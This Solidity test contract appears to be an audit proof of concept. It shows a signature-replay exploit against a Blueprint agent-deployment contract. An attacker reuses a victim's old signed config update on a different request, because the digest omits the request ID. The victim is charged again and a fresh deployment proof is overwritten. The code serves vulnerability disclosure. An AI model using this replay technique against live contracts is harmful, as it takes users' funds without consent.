// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_112_L02_r1 is ExhibitHarness {
    address alice;
    address bob;
    bytes32 projA;
    bytes32 projB;
    string config1 = "agent-config-v1";
    string config2 = "agent-config-v2";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1); // replaying a signature Alice produced earlier

        alice = vm.addr(0xA11CE);
        bob = makeAddr("bob");
        projA = projectId; // from BlueprintTest setUp
        projB = bytes32(uint256(keccak256("second-project-id")));

        adminSetup();
        (bytes32 reqA, bytes32 reqB) = aliceCreatesAgents();
        bytes memory sig1 = aliceUpdatesAndWorkerProofs(reqA, reqB);

        // register what to watch before any attack-side funds move
        _victim(alice);
        _attacker(bob);
        _protocol(0x7D8be0Dd8915E3511fFDDABDD631812be824f578); // fee collection wallet
        uint256 aliceBalBefore = mockToken.balanceOf(alice);

        // reqB must currently be in GeneratedProof with the fresh proof stored
        BlueprintCore.DeploymentStatus memory ds = blueprint.requestDeploymentStatus(reqB);
        assertTrue(ds.status == BlueprintCore.Status.GeneratedProof, "reqB not GeneratedProof");
        assertEq(blueprint.getDeploymentProof(reqB), "new-proof", "proof not stored");

        // ATTACK: Bob replays Alice's OLD signature (signed for projA/config1) but aims it at
        // reqB, a different deployment request. The digest contains no requestID, so it passes.
        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projA, reqB, config1, sig1
        );

        // 1) old config was applied to the wrong request and status was reset to Pickup
        ds = blueprint.requestDeploymentStatus(reqB);
        assertTrue(ds.status == BlueprintCore.Status.Pickup, "replay did not reset status");

        // 2) Alice was charged the update cost again for a request she never signed
        assertEq(
            mockToken.balanceOf(alice), aliceBalBefore - 10e18, "Alice not charged by replay"
        );

        // 3) worker can now resubmit an OLD proof, overwriting the fresh one
        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(projB, reqB, "old-stale-proof");
        assertEq(blueprint.getDeploymentProof(reqB), "old-stale-proof", "proof not overwritten");
    }

    function adminSetup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 10e18);
        mockToken.mint(alice, 1000e18);
        vm.startPrank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();
    }

    function aliceCreatesAgents() private returns (bytes32 reqA, bytes32 reqB) {
        vm.startPrank(alice);
        reqA = blueprint.createAgentWithToken(projA, "proposal-A", dummyAddress, "https://server", address(mockToken));
        reqB = blueprint.createAgentWithToken(projB, "proposal-B", dummyAddress, "https://server", address(mockToken));
        vm.stopPrank();
        // workers pick up both public deployment requests
        vm.startPrank(workerAddress);
        blueprint.submitDeploymentRequest(projA, reqA);
        blueprint.submitDeploymentRequest(projB, reqB);
        vm.stopPrank();
    }

    function signUpdate(bytes32 pId, string memory cfg) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pId, cfg, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        return abi.encodePacked(r, s, v);
    }

    function aliceUpdatesAndWorkerProofs(bytes32 reqA, bytes32 reqB) private returns (bytes memory sig1) {
        // first (old) signed update on projA/reqA
        sig1 = signUpdate(projA, config1);
        vm.prank(alice);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projA, reqA, config1, sig1);

        // second, newer signed update on the same request
        bytes memory sig2 = signUpdate(projA, config2);
        vm.prank(alice);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projA, reqA, config2, sig2);

        // worker submits proof of deployment for reqB -> GeneratedProof
        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(projB, reqB, "new-proof");
    }
}
